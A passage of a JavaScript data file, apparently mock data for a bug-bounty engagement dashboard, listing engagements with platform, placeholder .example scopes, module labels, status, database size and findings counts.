    { id: 'eng-08', name: 'kestrel-hr', platform: 'H1', scope: '*.kestrel-hr.example', module: 'oauth-crawler', status: 'live', dbSizeGb: 2.2, findings: 1, lastSeen: '9m ago' },
    { id: 'eng-09', name: 'ledger-box', platform: 'H1', scope: '*.ledger-box.example', module: 'passive-idle', status: 'idle', dbSizeGb: 1.9, findings: 1, lastSeen: '2h ago' },
    { id: 'eng-10', name: 'cobalt-mesh', platform: 'Private', scope: 'api.cobalt-mesh.example', module: 'passive-idle', status: 'idle', dbSizeGb: 1.4, findings: 0, lastSeen: '5h ago' },
    { id: 'eng-11', name: 'vector-ai', platform: 'BC', scope: '*.vector-ai.example', module: 'passive-idle', status: 'idle', dbSizeGb: 1.2, findings: 0, lastSeen: '8h ago' },
    { id: 'eng-12', name: 'strata-db', platform: 'H1', scope: 'console.strata-db.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.9, findings: 0, lastSeen: '1d ago' },
    { id: 'eng-13', name: 'quartz-mail', platform: 'Intigriti', scope: '*.quartz-mail.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.8, findings: 0, lastSeen: '1d ago' },
    { id: 'eng-14', name: 'nimble-ops', platform: 'BC', scope: 'app.nimble-ops.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.7, findings: 0, lastSeen: '2d ago' },
    { id: 'eng-15', name: 'harbor-vault', platform: 'Private', scope: '*.harbor-vault.example', module: 'passive-idle', status: 'idle', dbSizeGb: 1.1, findings: 0, lastSeen: '2d ago' },
    { id: 'eng-16', name: 'solstice-pay', platform: 'H1', scope: 'pay.solstice-pay.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.6, findings: 0, lastSeen: '3d ago' },
    { id: 'eng-17', name: 'meridian-docs', platform: 'BC', scope: '*.meridian-docs.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.5, findings: 0, lastSeen: '4d ago' },
    { id: 'eng-18', name: 'axon-relay', platform: 'Intigriti', scope: 'ws.axon-relay.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.6, findings: 0, lastSeen: '4d ago' },
    { id: 'eng-19', name: 'signal-grid', platform: 'H1', scope: '*.signal-grid.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.5, findings: 0, lastSeen: '5d ago' },
    { id: 'eng-20', name: 'cipher-auth', platform: 'Private', scope: 'sso.cipher-auth.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.7, findings: 0, lastSeen: '6d ago' },
    { id: 'eng-21', name: 'drift-ci', platform: 'H1', scope: 'ci.drift-ci.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.5, findings: 0, lastSeen: '8d ago' },
    { id: 'eng-22', name: 'beacon-iot', platform: 'BC', scope: 'api.beacon-iot.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.5, findings: 0, lastSeen: '11d ago' },
    { id: 'eng-23', name: 'atlas-forms', platform: 'H1', scope: '*.atlas-forms.example', module: 'passive-idle', status: 'idle', dbSizeGb: 0.5, findings: 0, lastSeen: '14d ago' }
  ]
};
